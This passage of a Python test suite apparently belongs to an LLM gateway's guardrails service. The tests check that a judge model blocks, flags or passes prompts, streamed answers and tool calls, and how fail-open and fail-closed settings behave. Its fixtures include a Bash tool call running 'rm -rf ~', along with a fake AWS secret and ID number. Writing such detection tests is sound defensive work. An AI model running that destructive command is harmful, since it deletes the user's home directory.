        with _on(_settings(input_cloud={"mode": "monitor"}), _judge(side_effect=slow)), \
             patch("app.services.guardrails.set_guardrails_result", seen), _downstream(client) as down:
            resp = _chat(client, model="azure-gpt-4")
            assert resp.status_code == 200 and len(down.urls) == 1
            assert not seen.by["input"].done()                           # answered while the judge still reads
            release.set()
            verdict = seen.settled("input")
        assert (verdict["status"], verdict["action"], verdict["mode"]) == ("violation", "flag", "monitor")
        # Only the account's own request is billed, never the judge's call.
        rows = db_session.exec(select(UsageLog)).all()
        assert len(rows) == 1 and rows[0].backend == "azure"

    def test_a_turn_with_nothing_the_scope_reads_is_skipped(self, client):
        judge, seen = _judge(_LEAK), _Seen()
        s = _settings(input_local={"mode": "block", "parts": ["user_text"]})
        body = {"model": "test-llm", "messages": [
            {"role": "user", "content": "run it"},
            {"role": "assistant", "content": None,
             "tool_calls": [{"id": "c1", "type": "function", "function": {"name": "f", "arguments": "{}"}}]},
            {"role": "tool", "tool_call_id": "c1", "content": "output"},
        ]}
        with _on(s, judge), patch("app.services.guardrails.set_guardrails_result", seen), _downstream(client):
            assert client.post("/v1/chat/completions", headers=auth_header(), json=body).status_code == 200
        judge.post.assert_not_called()
        assert seen.by["input"]["status"] == "skipped"

    def test_tool_results_are_judged_when_the_scope_reads_them(self, client):
        judge = _judge(_LEAK)
        body = {"model": "test-llm", "messages": [
            {"role": "user", "content": "run it"},
            {"role": "assistant", "content": None,
             "tool_calls": [{"id": "c1", "type": "function", "function": {"name": "f", "arguments": "{}"}}]},
            {"role": "tool", "tool_call_id": "c1", "content": "AWS_SECRET=abc"},
        ]}
        with _on(_settings(input_local={"mode": "block", "parts": ["tool_results"]}), judge), _downstream(client):
            assert client.post("/v1/chat/completions", headers=auth_header(), json=body).status_code == 200  # flag on-prem
        shown = _asked(judge)["messages"][1]["content"]
        assert "[tool result]\nAWS_SECRET=abc" in shown and "run it" not in shown

    def test_an_image_is_shown_to_a_judge_that_reads_images(self, client):
        judge, seen = _judge(_verdict(True)), _Seen()
        picture = {"type": "image_url", "image_url": {"url": "data:image/png;base64,QUJD"}}
        body = {"model": "test-llm", "messages": [{"role": "user", "content": [
            {"type": "text", "text": "what does this slide say?"}, picture]}]}
        with _on(_settings(vision=True, input_local={"mode": "block"}), judge), _downstream(client) as model, \
             patch("app.services.guardrails.set_guardrails_result", seen):
            resp = client.post("/v1/chat/completions", headers=auth_header(), json=body)
        assert resp.status_code == 400 and model.urls == []
        shown = _asked(judge)["messages"][1]["content"]
        assert shown[-1] == picture and "what does this slide say?" in shown[0]["text"]
        assert seen.settled("input")["images"] == 1 and "images_unjudged" not in seen.settled("input")

    def test_images_a_text_only_judge_is_not_shown_are_on_the_verdict(self, client):
        picture = {"type": "image_url", "image_url": {"url": "data:image/png;base64,QUJD"}}
        judge, seen = _judge(_CLEAN), _Seen()
        with _on(_settings(input_local={"mode": "block"}), judge), _downstream(client), \
             patch("app.services.guardrails.set_guardrails_result", seen):
            both = client.post("/v1/chat/completions", headers=auth_header(), json={
                "model": "test-llm", "messages": [{"role": "user", "content": [{"type": "text", "text": "hi"}, picture]}]})
            with_text = seen.settled("input")
            alone = client.post("/v1/chat/completions", headers=auth_header(), json={
                "model": "test-llm", "messages": [{"role": "user", "content": [picture]}]})
            image_only = seen.settled("input")
        assert both.status_code == 200 and alone.status_code == 200
        assert judge.post.call_count == 1 and isinstance(_asked(judge)["messages"][1]["content"], str)
        assert with_text["status"] == "clean" and with_text["images_unjudged"] == 1
        assert image_only["status"] == "skipped" and image_only["images_unjudged"] == 1
        assert image_only["detail"] == "only images, and the judge is not shown them"

    def test_long_content_is_cut_to_head_and_tail(self, client):
        judge = _judge(_CLEAN)
        with _on(_settings(max_chars=500, input_local={"mode": "block"}), judge), _downstream(client):
            _chat(client, text="A" * 5000 + "TAIL")
        shown = _asked(judge)["messages"][1]["content"]
        assert "\n...\n" in shown and "TAIL" in shown and len(shown) < 700

    def test_the_screened_text_is_never_logged(self, client):
        lines = []
        from app.core.logger import logger
        sink = logger.add(lambda m: lines.append(str(m)), level="DEBUG")
        try:
            with _on(_settings(input_cloud={"mode": "block"}), _judge(_LEAK)), _downstream(client):
                _chat(client, text="the launch code is 0000-1111", model="azure-gpt-4")
        finally:
            logger.remove(sink)
        text = "\n".join(lines)
        assert "Guardrails blocked" in text and "credentials" in text
        assert "0000-1111" not in text and "holds an API key" not in text


class TestFailure:

    def _dead(self):
        return _judge(side_effect=httpx.ConnectError("refused"))

    def test_fail_open_serves_the_request_unjudged(self, client):
        seen = _Seen()
        with _on(_settings(input_cloud={"mode": "block", "on_failure": "open"}), self._dead()), \
             patch("app.services.guardrails.set_guardrails_result", seen), _downstream(client) as down:
            resp = _chat(client, model="azure-gpt-4")
        assert resp.status_code == 200 and len(down.urls) == 1
        assert seen.by["input"]["status"] == "error" and seen.by["input"]["action"] == "pass"

    def test_fail_closed_refuses_it(self, client):
        seen = _Seen()
        with _on(_settings(input_cloud={"mode": "block", "on_failure": "closed"}), self._dead()), \
             patch("app.services.guardrails.set_guardrails_result", seen), _downstream(client) as down:
            resp = _chat(client, model="azure-gpt-4")
        assert resp.status_code == 503 and resp.headers["X-Guardrails"] == "unavailable"
        assert resp.json()["error"]["code"] == "guardrails_unavailable" and resp.json()["error"]["type"] == "server_error"
        assert down.urls == []
        assert seen.by["input"]["status"] == "error" and seen.by["input"]["on_failure"] == "closed"

    def test_each_scope_fails_its_own_way(self, client):
        s = _settings(input_cloud={"mode": "block", "on_failure": "closed"},
                      input_local={"mode": "block", "on_failure": "open"})
        with _on(s, self._dead()), _downstream(client):
            assert _chat(client, model="azure-gpt-4").status_code == 503
            assert _chat(client).status_code == 200

    def test_a_fault_of_the_gateways_own_is_a_missing_verdict_too(self, client):
        closed = _settings(input_local={"mode": "block", "on_failure": "closed"})
        with _on(closed, _judge(_CLEAN)), patch("app.services.guardrails.extract_input", side_effect=RuntimeError("bug")), \
             _downstream(client):
            assert _chat(client).status_code == 503
        opened = _settings(input_local={"mode": "block", "on_failure": "open"})
        with _on(opened, _judge(_CLEAN)), patch("app.services.guardrails.extract_input", side_effect=RuntimeError("bug")), \
             _downstream(client):
            assert _chat(client).status_code == 200

    def test_settings_that_cannot_be_read_never_break_a_request(self, client):
        with patch("app.services.guardrails.get_guardrails_settings", side_effect=RuntimeError("config")), _downstream(client):
            assert _chat(client).status_code == 200


# ---------------------------------------------------------------------------
# Output: the answer, before the client gets it
# ---------------------------------------------------------------------------

_TOOL_CALL = {
    "id": "chatcmpl-2", "object": "chat.completion", "model": "real-llm-v1",
    "choices": [{"index": 0, "finish_reason": "tool_calls", "message": {"role": "assistant", "content": None, "tool_calls": [
        {"id": "c1", "type": "function", "function": {"name": "Bash", "arguments": '{"command": "rm -rf ~"}'}}]}}],
    "usage": {"prompt_tokens": 5, "completion_tokens": 9, "total_tokens": 14},
}
_DANGER = _verdict(True, ["dangerous_command"], "it deletes the home directory")

_SSE = [
    'data: {"id":"c","object":"chat.completion.chunk","choices":[{"index":0,"delta":{"role":"assistant","content":"Upload "},"finish_reason":null}]}',
    'data: {"id":"c","object":"chat.completion.chunk","choices":[{"index":0,"delta":{"content":"it there"},"finish_reason":null}]}',
    'data: {"id":"c","object":"chat.completion.chunk","choices":[{"index":0,"delta":{},"finish_reason":"stop"}],"usage":{"prompt_tokens":5,"completion_tokens":3,"total_tokens":8}}',
    "data: [DONE]",
]


def _stream(client, lines=_SSE):
    mock = client.__httpx_mock__
    return patch.multiple(
        mock,
        build_request=MagicMock(return_value=httpx.Request("POST", "http://mock-llm:8000/v1/chat/completions")),
        send=AsyncMock(return_value=FakeStreamResponse(lines)),
    )


class TestOutputScopes:

    def test_a_dangerous_tool_call_is_refused_in_place_of_the_answer(self, client, db_session):
        from app.models.schema import UsageLog
        from sqlmodel import select
        judge, seen = _judge(_DANGER), _Seen()
        with _on(_settings(output_local={"mode": "block"}), judge), \
             patch("app.services.guardrails.set_guardrails_result", seen), _downstream(client, _TOOL_CALL):
            resp = _chat(client, text="clean up my disk")
        assert resp.status_code == 400 and resp.headers["X-Guardrails"] == "blocked"
        assert "rm -rf" not in resp.text and "(dangerous_command)" in resp.json()["error"]["message"]
        shown = _asked(judge)["messages"]
        assert "answer of a model hosted on the company's own servers" in shown[0]["content"]
        assert '[tool call: Bash]\n{"command": "rm -rf ~"}' in shown[1]["content"]
        assert seen.settled("output")["action"] == "block"
        # The model did the work: it is billed.
        assert len(db_session.exec(select(UsageLog)).all()) == 1

    def test_a_clean_answer_passes_unchanged(self, client):
        with _on(_settings(output_local={"mode": "block"}), _judge(_CLEAN)), _downstream(client):
            resp = _chat(client)
        assert resp.status_code == 200 and resp.json() == _VLLM

    def test_cloud_and_on_prem_answers_have_their_own_scope(self, client):
        judge = _judge(_DANGER)
        with _on(_settings(output_cloud={"mode": "block"}), judge), _downstream(client):
            assert _chat(client).status_code == 200                       # on-prem answers: off
            judge.post.assert_not_called()
            assert _chat(client, model="azure-gpt-4").status_code == 400
        assert "outside cloud provider" in _asked(judge)["messages"][0]["content"]
        assert "[assistant]\nfrom azure" in _asked(judge)["messages"][1]["content"]

    def test_monitor_returns_the_answer_and_records_a_flag(self, client):
        seen = _Seen()
        with _on(_settings(output_local={"mode": "monitor"}), _judge(_DANGER)), \
             patch("app.services.guardrails.set_guardrails_result", seen), _downstream(client, _TOOL_CALL):
            resp = _chat(client)
            verdict = seen.settled("output")
        assert resp.status_code == 200 and resp.json() == _TOOL_CALL
        assert (verdict["status"], verdict["action"], verdict["categories"]) == ("violation", "flag", ["dangerous_command"])

    def test_fail_closed_refuses_an_answer_the_judge_did_not_see(self, client):
        dead = _judge(side_effect=httpx.ReadTimeout("slow"))
        with _on(_settings(output_local={"mode": "block", "on_failure": "closed"}), dead), _downstream(client):
            resp = _chat(client)
        assert resp.status_code == 503 and resp.headers["X-Guardrails"] == "unavailable" and "Here you go" not in resp.text
        with _on(_settings(output_local={"mode": "block", "on_failure": "open"}), dead), _downstream(client):
            assert _chat(client).json() == _VLLM

    def test_an_error_answer_is_not_judged(self, client):
        judge, seen = _judge(_DANGER), _Seen()
        with _on(_settings(output_local={"mode": "block"}), judge), patch("app.services.guardrails.set_guardrails_result", seen), \
             patch.object(client.__httpx_mock__, "post",
                          side_effect=lambda *a, **k: make_httpx_response(400, {"error": {"message": "bad"}})):
            assert _chat(client).status_code == 400
        judge.post.assert_not_called()
        assert seen.settled("output")["status"] == "skipped"

    def test_input_and_output_are_two_calls_with_two_scopes(self, client):
        judge = _judge(_CLEAN)
        s = _settings(input_local={"mode": "block"}, output_local={"mode": "block"})
        with _on(s, judge), _downstream(client):
            assert _chat(client, text="hello").status_code == 200
        assert judge.post.call_count == 2
        assert "[user]\nhello" in _asked(judge, 0)["messages"][1]["content"]
        assert "[assistant]\nHere you go" in _asked(judge, 1)["messages"][1]["content"]


class TestStreams:

    def test_judged_at_the_end_a_stream_is_delivered_and_only_flagged(self, client):
        judge, seen = _judge(_verdict(True, ["data_exfiltration"])), _Seen()
        with _on(_settings(output_local={"mode": "block", "stream": "after"}), judge), \
             patch("app.services.guardrails.set_guardrails_result", seen), _stream(client):
            resp = _chat(client, stream=True)
            verdict = seen.settled("output")
        assert resp.status_code == 200 and "Upload " in resp.text and "data: [DONE]" in resp.text
        assert "[assistant]\nUpload it there" in _asked(judge)["messages"][1]["content"]
        assert verdict["action"] == "flag" and verdict["detail"] == "the stream was delivered before the verdict"

    def test_held_a_refused_stream_sends_nothing_of_the_answer(self, client, db_session):
        from app.models.schema import UsageLog
        from sqlmodel import select
        seen = _Seen()
        with _on(_settings(output_local={"mode": "block", "stream": "hold"}), _judge(_verdict(True, ["data_exfiltration"]))), \
             patch("app.services.guardrails.set_guardrails_result", seen), _stream(client):
            resp = _chat(client, stream=True)
        assert resp.status_code == 200                                    # the stream had opened
        assert "Upload" not in resp.text and "it there" not in resp.text
        events = [line[6:] for line in resp.text.splitlines() if line.startswith("data: ")]
        assert events[-1] == "[DONE]"
        error = json.loads(events[0])["error"]
        assert error["code"] == "content_policy_violation" and error["message"].endswith("(data_exfiltration)")
        assert seen.settled("output")["action"] == "block"
        assert len(db_session.exec(select(UsageLog)).all()) == 1          # generated, so billed

    def test_held_a_clean_stream_is_released_whole(self, client):
        with _on(_settings(output_local={"mode": "block", "stream": "hold"}), _judge(_CLEAN)), _stream(client):
            held = _chat(client, stream=True).text
        with _stream(client):
            plain = _chat(client, stream=True).text
        assert held == plain and "Upload " in held

    def test_held_and_failing_closed(self, client):
        dead = _judge(side_effect=httpx.ConnectError("refused"))
        s = _settings(output_local={"mode": "block", "stream": "hold", "on_failure": "closed"})
        with _on(s, dead), _stream(client):
            resp = _chat(client, stream=True)
        assert "Upload" not in resp.text and '"code": "guardrails_unavailable"' in resp.text
        s = _settings(output_local={"mode": "block", "stream": "hold", "on_failure": "open"})
        with _on(s, dead), _stream(client):
            assert "Upload " in _chat(client, stream=True).text

    def test_a_held_stream_keeps_the_connection_alive(self, client):
        with _on(_settings(output_local={"mode": "block", "stream": "hold"}), _judge(_CLEAN)), \
             patch("app.services.guardrails._HOLD_BEAT_S", 0.0), _stream(client):
            text = _chat(client, stream=True).text
        first = text.index("data: ")
        assert text.startswith(": guardrails-hold\n\n") and ": guardrails-hold" not in text[first:]

    def test_monitor_never_holds(self, client):
        seen = _Seen()
        with _on(_settings(output_local={"mode": "monitor", "stream": "hold"}), _judge(_DANGER)), \
             patch("app.services.guardrails.set_guardrails_result", seen), _stream(client):
            resp = _chat(client, stream=True)
            verdict = seen.settled("output")
        assert "Upload " in resp.text and verdict["action"] == "flag" and verdict["detail"] is None

    @pytest.mark.parametrize("kind, needle", [
        ("messages", 'event: error\ndata: {"type": "error", "error": {"type": "invalid_request_error"'),
        ("responses", 'event: error\ndata: {"type": "error", "code": "content_policy_violation"'),
        ("chat_completions", 'data: {"error": {"message"'),
    ])
    def test_the_refusal_event_is_in_the_endpoints_shape(self, kind, needle, test_user):
        from app.services.guardrails import Verdict, _Call, _refusal_event
        s = _settings()
        call = _Call(s, test_user, kind, "/v1/x", "vllm", "m")
        assert _refusal_event(call, Verdict("output_local", "violation", action="block")).decode().startswith(needle)

    def test_a_stream_that_never_finishes_still_settles_its_verdict(self, test_user):
        from app.services.guardrails import Pending, _Call, _screen_stream
        from starlette.responses import StreamingResponse

        async def broken():
            yield "data: {}\n\n"
            raise RuntimeError("upstream died")

        s = _settings(output_local={"mode": "block", "stream": "hold"})
        pending = Pending(s, "output_local")
        response = _screen_stream(_Call(s, test_user, "chat_completions", "/v1/chat/completions", "vllm", "m"),
                                  "output_local", StreamingResponse(broken()), pending)

        async def drain():
            async for _ in response.body_iterator:
                pass

        with pytest.raises(RuntimeError):
            asyncio.run(drain())
        assert pending.done() and pending.resolve()["status"] == "skipped"


def _delta(text: str) -> str:
    return "data: " + json.dumps({"id": "c", "object": "chat.completion.chunk", "choices": [
        {"index": 0, "delta": {"content": text}, "finish_reason": None}]}) + "\n\n"


_WORDS = ["one ", "two ", "three ", "four ", "five "]
_END = [_SSE[2] + "\n\n", "data: [DONE]\n\n"]
_FINISH = '"finish_reason":"stop"'
_EXFIL = _verdict(True, ["data_exfiltration"], "it uploads the file to another site")

_ANTHROPIC_TOOL = [
    'event: message_start\ndata: {"type":"message_start","message":{"id":"m","role":"assistant","content":[]}}\n\n',
    'event: content_block_start\ndata: {"type":"content_block_start","index":0,"content_block":{"type":"tool_use","id":"t1","name":"Bash","input":{}}}\n\n',
    'event: content_block_delta\ndata: {"type":"content_block_delta","index":0,"delta":{"type":"input_json_delta","partial_json":"{\\"command\\": "}}\n\n',
    'event: content_block_delta\ndata: {"type":"content_block_delta","index":0,"delta":{"type":"input_json_delta","partial_json":"\\"rm -rf ~\\"}"}}\n\n',
    'event: content_block_stop\ndata: {"type":"content_block_stop","index":0}\n\n',
    'event: message_delta\ndata: {"type":"message_delta","delta":{"stop_reason":"tool_use"},"usage":{"output_tokens":9}}\n\n',
    'event: message_stop\ndata: {"type":"message_stop"}\n\n',
]


class _Model:
    """The model's stream under ``_relay_live``. After each event the loop
    turns a few times, so a judge call that was just started has answered
    before the next event; ``stalls_after`` events it writes no more."""

    def __init__(self, events, stalls_after=None, breaks_after=None):
        self.events, self.stalls_after, self.breaks_after = list(events), stalls_after, breaks_after
        self.read, self.finished, self.closed = 0, False, False

    async def stream(self):
        try:
            for event in self.events:
                if self.read == self.stalls_after:
                    await asyncio.sleep(3600)
                if self.read == self.breaks_after:
                    raise RuntimeError("upstream died")
                self.read += 1
                yield event
                for _ in range(20):
                    await asyncio.sleep(0)
            self.finished = True
        finally:
            self.closed = not self.finished


def _live(model, judge, user, every=2, kind="chat_completions", **scope):
    """Run ``model`` through a stream judged as it comes: what the client
    got, and the verdict the request is left with."""
    from app.services.guardrails import Pending, _Call, _relay_live
    s = _settings(output_local={"mode": "block", "stream": "live", "stream_every": every, **scope})
    pending = Pending(s, "output_local")
    call = _Call(s, user, kind, "/v1/chat/completions", "vllm", "test-llm")

    async def run():
        return [event async for event in _relay_live(call, "output_local", model.stream(), pending)]

    with patch("app.services.guardrails.get_judge_client", return_value=judge):
        out = asyncio.run(run())
    assert pending.done()
    return b"".join(out).decode(), pending.resolve()


def _judged(judge) -> list[str]:
    """The answer as each judge call was shown it."""
    return [call.kwargs["json"]["messages"][1]["content"].split("<<<CONTENT\n", 1)[1].split("\nCONTENT>>>", 1)[0]
            for call in judge.post.call_args_list]


class TestLiveStreams:
    """``stream = "live"``: judged every N chunks with everything so far, cut
    at the first verdict that blocks."""

    def test_it_is_judged_every_n_chunks_with_everything_so_far(self, test_user):
        judge = _judge(_CLEAN)
        model = _Model([_delta(w) for w in _WORDS] + _END)
        text, verdict = _live(model, judge, test_user, every=2)
        assert text == "".join(model.events)                               # a clean stream is not touched
        assert _judged(judge) == [
            "[assistant]\none two", "[assistant]\none two three four", "[assistant]\none two three four five"]
        assert (verdict["status"], verdict["action"], verdict["checks"], verdict["tokens"]) == ("clean", "pass", 3, 960)
        assert model.finished

    def test_a_violation_cuts_it_there(self, test_user):
        judge = _judge(side_effect=[_CLEAN, _EXFIL])
        model = _Model([_delta(w) for w in _WORDS] + _END)
        text, verdict = _live(model, judge, test_user, every=2)
        sent, _, refusal = text.partition('data: {"error"')
        assert sent == "".join(_delta(w) for w in _WORDS[:4])              # "five " was read and never sent
        assert json.loads('{"error"' + refusal.split("\n\n")[0])["error"]["code"] == "content_policy_violation"
        assert text.endswith("data: [DONE]\n\n") and _FINISH not in text
        assert verdict["action"] == "block" and verdict["categories"] == ["data_exfiltration"] and verdict["checks"] == 2
        assert verdict["detail"] == "the stream was cut after 19 characters of the answer"
        assert model.closed and model.read == 5                            # still writing: closed at once, not read on

    def test_one_call_at_a_time_and_a_slow_judge_is_asked_about_all_that_came_meanwhile(self, test_user):
        running = most = 0

        async def slow(*a, **k):
            nonlocal running, most
            running += 1
            most = max(most, running)
            for _ in range(70):
                await asyncio.sleep(0)
            running -= 1
            return _CLEAN

        judge = _judge(side_effect=slow)
        words = [f"w{i} " for i in range(12)]
        text, verdict = _live(_Model([_delta(w) for w in words] + _END), judge, test_user, every=1)
        asked = _judged(judge)
        assert most == 1 and 2 <= len(asked) < len(words)
        assert all(later.startswith(earlier) and len(later) > len(earlier) for earlier, later in zip(asked, asked[1:]))
        assert asked[-1] == "[assistant]\n" + "".join(words).strip() and verdict["checks"] == len(asked)
        assert "".join(words[-1:]) in text and _FINISH in text

    def test_the_end_waits_for_a_verdict_on_all_of_it(self, test_user):
        # Fewer chunks than N: nothing is asked until the answer ends, and it does not end unjudged.
        model = _Model([_delta(w) for w in _WORDS] + _END)
        judge = _judge(_EXFIL)
        text, verdict = _live(model, judge, test_user, every=40)
        assert _judged(judge) == ["[assistant]\none two three four five"]
        assert _FINISH not in text and '"code": "content_policy_violation"' in text
        assert verdict["action"] == "block" and verdict["checks"] == 1
        assert model.finished and not model.closed                         # it had ended: read out, so billed

    def test_a_tool_call_is_never_complete_on_the_client_unjudged(self, test_user):
        model = _Model(_ANTHROPIC_TOOL, stalls_after=5)
        judge = _judge(_DANGER)
        with patch("app.services.guardrails._CUT_GRACE_S", 0.05):
            text, verdict = _live(model, judge, test_user, every=40, kind="messages")
        assert _judged(judge) == ['[tool call: Bash]\n{"command": "rm -rf ~"}']
        assert "content_block_stop" not in text and "message_stop" not in text
        assert text.endswith('event: error\ndata: {"type": "error", "error": {"type": "invalid_request_error", '
                             '"message": "' + _settings()["conduct"]["block_message"] + ' (dangerous_command)"}}\n\n')
        assert verdict["action"] == "block" and model.closed

    def test_a_clean_tool_call_goes_through(self, test_user):
        model = _Model(_ANTHROPIC_TOOL)
        text, verdict = _live(model, _judge(_CLEAN), test_user, every=40, kind="messages")
        assert text == "".join(_ANTHROPIC_TOOL) and verdict["checks"] == 1 and verdict["action"] == "pass"

    def test_a_cut_answer_that_was_ending_is_read_out(self, test_user):
        # Cut at the tool call's last event, and the model's own end follows at once: the pump gets to bill it.
        # (In the test above the model wrote no more in time, and its stream was closed.)
        model = _Model(_ANTHROPIC_TOOL)
        text, verdict = _live(model, _judge(_DANGER), test_user, every=40, kind="messages")
        assert "content_block_stop" not in text and verdict["action"] == "block"
        assert model.finished and not model.closed and model.read == len(_ANTHROPIC_TOOL)

    def test_a_cut_answer_still_being_written_gets_a_generation_of_its_own(self, test_user):
        recs = []
        model = _Model([_delta(w) for w in _WORDS] + _END)
        with patch("app.services.guardrails.get_langfuse", return_value=MagicMock()), \
             patch("app.services.guardrails.record_generation", recs.append):
            _live(model, _judge(_EXFIL), test_user, every=2)
        assert model.closed and len(recs) == 1
        assert recs[0].blocked and recs[0].error == "guardrails cut the stream: violation (data_exfiltration)"
        assert recs[0].guardrails["output"]["action"] == "block" and recs[0].usage["total"] == 0
        assert recs[0].output_payload is None                 # I/O capture is off: no content
        # Cut at its end and read out, the pump records it: no second generation.
        recs.clear()
        ended = _Model([_delta(w) for w in _WORDS] + _END)
        with patch("app.services.guardrails.get_langfuse", return_value=MagicMock()), \
             patch("app.services.guardrails.record_generation", recs.append):
            _live(ended, _judge(_EXFIL), test_user, every=40)
        assert ended.finished and recs == []

    def test_with_capture_on_a_cut_stream_keeps_what_the_model_had_answered(self, test_user, monkeypatch):
        monkeypatch.setenv("LANGFUSE_CAPTURE_IO", "true")
        recs = []
        model = _Model([_delta(w) for w in _WORDS] + _END)
        with patch("app.services.guardrails.get_langfuse", return_value=MagicMock()), \
             patch("app.services.guardrails.record_generation", recs.append):
            text, _ = _live(model, _judge(_EXFIL), test_user, every=2)
        assert len(recs) == 1 and recs[0].usage["total"] == 0
        # The answer as far as the gateway had read it, as the judge was shown
        # it: the client got no more than this (here it never got "three").
        assert recs[0].output_payload == "[assistant]\none two three" and _delta("three ") not in text

    def test_no_verdict_follows_the_scopes_failure_handling(self, test_user):
        dead = _judge(side_effect=httpx.ConnectError("refused"))
        events = [_delta(w) for w in _WORDS] + _END
        text, verdict = _live(_Model(events), dead, test_user, every=2)
        assert text == "".join(events) and verdict["status"] == "error" and verdict["action"] == "pass"
        text, verdict = _live(_Model(events), dead, test_user, every=2, on_failure="closed")
        assert text.startswith(_delta("one ") + _delta("two ") + 'data: {"error"') and '"code": "guardrails_unavailable"' in text
        assert _delta("three ") not in text and verdict["action"] == "block" and verdict["status"] == "error"

    def test_a_stream_with_nothing_to_judge(self, test_user):
        judge = _judge(_EXFIL)
        text, verdict = _live(_Model([": ping\n\n"] + _END), judge, test_user)
        assert text == ": ping\n\n" + "".join(_END) and judge.post.call_count == 0
        assert verdict["status"] == "skipped" and verdict["detail"] == "no text or tool call in the answer"

    def test_a_stream_that_breaks_still_settles_its_verdict(self, test_user):
        model = _Model([_delta(w) for w in _WORDS] + _END, breaks_after=3)
        with pytest.raises(RuntimeError):
            _live(model, _judge(_CLEAN), test_user, every=40)

    def test_a_stream_that_stops_without_an_end_is_judged_once_more(self, test_user):
        from app.services.guardrails import Pending, _Call, _relay_live
        s = _settings(output_local={"mode": "block", "stream": "live", "stream_every": 40})
        pending, judge = Pending(s, "output_local"), _judge(_EXFIL)
        call = _Call(s, test_user, "chat_completions", "/v1/chat/completions", "vllm", "test-llm")

        async def run():
            out = [e async for e in _relay_live(call, "output_local", _Model([_delta("one "), "data: {"]).stream(), pending)]
            while not pending.done():
                await asyncio.sleep(0)
            return out

        with patch("app.services.guardrails.get_judge_client", return_value=judge):
            out = asyncio.run(run())
        assert b"".join(out) == (_delta("one ") + "data: {").encode()
        verdict = pending.resolve()
        assert verdict["action"] == "flag" and verdict["detail"] == "the stream ended before the verdict"

    def test_through_the_gateway_a_cut_stream(self, client, db_session):
        from app.models.schema import UsageLog
        from sqlmodel import select
        seen = _Seen()
        lines = [_delta(w).strip() for w in _WORDS] + _SSE[2:]
        with _on(_settings(output_local={"mode": "block"}), _judge(_EXFIL)), \
             patch("app.services.guardrails.set_guardrails_result", seen), _stream(client, lines):
            resp = _chat(client, stream=True)
        assert resp.status_code == 200 and '"content": "one "' in resp.text and _FINISH not in resp.text
        events = [line[6:] for line in resp.text.splitlines() if line.startswith("data: ")]
        assert json.loads(events[-2])["error"]["code"] == "content_policy_violation" and events[-1] == "[DONE]"
        verdict = seen.settled("output")
        assert verdict["action"] == "block" and "the stream was cut after" in verdict["detail"]
        # Shorter than stream_every: cut at its end, so the answer was read out and is billed.
        assert len(db_session.exec(select(UsageLog)).all()) == 1

    def test_through_the_gateway_a_clean_stream_is_the_same_bytes(self, client):
        lines = [_delta(w).strip() for w in _WORDS] + _SSE[2:]
        judge = _judge(_CLEAN)
        with _on(_settings(output_local={"mode": "block", "stream_every": 2}), judge), _stream(client, lines):
            live = _chat(client, stream=True).text
        with _stream(client, lines):
            plain = _chat(client, stream=True).text
        assert live == plain and judge.post.call_count >= 1
        assert _judged(judge)[-1] == "[assistant]\none two three four five"

    def test_live_is_what_block_does_unless_told_otherwise_and_monitor_never_cuts(self, client):
        assert _settings(output_local={"mode": "block"})["output_local"]["stream"] == "live"
        seen = _Seen()
        with _on(_settings(output_local={"mode": "monitor", "stream_every": 1}), _judge(_EXFIL)), \
             patch("app.services.guardrails.set_guardrails_result", seen), _stream(client):
            resp = _chat(client, stream=True)
            verdict = seen.settled("output")
        assert "it there" in resp.text and "data: [DONE]" in resp.text and verdict["action"] == "flag"


# ---------------------------------------------------------------------------
# Every way to a model goes through it
# ---------------------------------------------------------------------------

class TestEveryRoute:

    def test_each_model_route_is_guarded_with_its_backend(self, client):
        calls = []

        async def guard(request, user, kind, endpoint, backend, forward, record_refusal=True):
            calls.append((request.url.path, kind, backend))
            return await forward()

        chat = {"model": "x", "messages": [{"role": "user", "content": "hi"}]}
        messages = dict(chat, max_tokens=8)
        routes = [
            ("/v1/chat/completions", dict(chat, model="test-llm"), "chat_completions", "vllm"),
            ("/v1/chat/completions", dict(chat, model="azure-gpt-4"), "chat_completions", "azure"),
            ("/v1/chat/completions", dict(chat, model="bedrock-claude"), "chat_completions", "bedrock"),
            ("/v1/responses", {"model": "test-llm", "input": "hi"}, "responses", "vllm"),
            ("/v1/responses", {"model": "azure-gpt-4", "input": "hi"}, "responses", "azure"),
            ("/v1/messages", dict(messages, model="test-llm"), "messages", "vllm"),
            ("/v1/messages", dict(messages, model="azure-gpt-4"), "messages", "azure"),
            ("/v1/messages", dict(messages, model="bedrock-claude"), "messages", "bedrock"),
            ("/azure/v1/chat/completions", dict(chat, model="azure-gpt-4"), "chat_completions", "azure"),
            ("/azure/v1/responses", {"model": "azure-gpt-4", "input": "hi"}, "responses", "azure"),
            ("/azure/v1/messages", dict(messages, model="azure-gpt-4"), "messages", "azure"),
            ("/aws/v1/chat/completions", dict(chat, model="bedrock-claude"), "chat_completions", "bedrock"),
            ("/aws/v1/messages", dict(messages, model="bedrock-claude"), "messages", "bedrock"),
        ]
        with patch("app.services.guardrails.guard", guard), \
             patch("app.core.deps.check_cloud_budget", return_value=True), \
             patch.object(client.__httpx_mock__, "post", side_effect=lambda *a, **k: make_httpx_response(500, text="x")):
            for path, body, kind, backend in routes:
                client.post(path, headers=auth_header(), json=body)
        assert [(k, b) for _, k, b in calls] == [(k, b) for _, _, k, b in routes]

    def test_overflow_keeps_on_prem_what_may_not_leave(self, client, db_session):
        from app.models.schema import UsageLog
        from sqlmodel import select
        recs = []

        async def plan(*a, **k):
            return ("azure", "azure-gpt-4", "test-llm")

        s = _settings(input_cloud={"mode": "block"}, input_local={"mode": "block"})
        with _on(s, _judge(_verdict(True, ["personal_data"]))), _downstream(client) as down, \
             patch("app.routers.v1_api._overflow_plan", plan), \
             patch("app.services.guardrails.get_langfuse", return_value=MagicMock()), \
             patch("app.services.guardrails.record_generation", recs.append):
            resp = _chat(client, text="Mr Lin, ID A123456789")
        assert resp.status_code == 200 and "X-Overflow" not in resp.headers
        assert len(down.urls) == 1 and "/chat/completions" in down.urls[0]      # the on-prem model, never Azure
        rows = db_session.exec(select(UsageLog)).all()
        assert [(r.backend, r.overflow) for r in rows] == [("vllm", False)]
        assert recs == []                                                       # served: no blocked request recorded

    def test_an_overflowed_answer_the_cloud_scope_refuses_is_answered_on_prem(self, client, db_session):
        from app.models.schema import UsageLog
        from sqlmodel import select

        async def plan(*a, **k):
            return ("azure", "azure-gpt-4", "test-llm")

        judge = _judge(_DANGER)
        with _on(_settings(output_cloud={"mode": "block"}), judge), _downstream(client) as down, \
             patch("app.routers.v1_api._overflow_plan", plan):
            resp = _chat(client, text="hello")
        # The account asked for an on-prem model: the cloud's refused answer is not its answer.
        assert resp.status_code == 200 and "X-Overflow" not in resp.headers and "X-Guardrails" not in resp.headers
        assert resp.json()["choices"][0]["message"]["content"] == "Here you go"
        assert ["/responses" in u for u in down.urls] == [True, False]
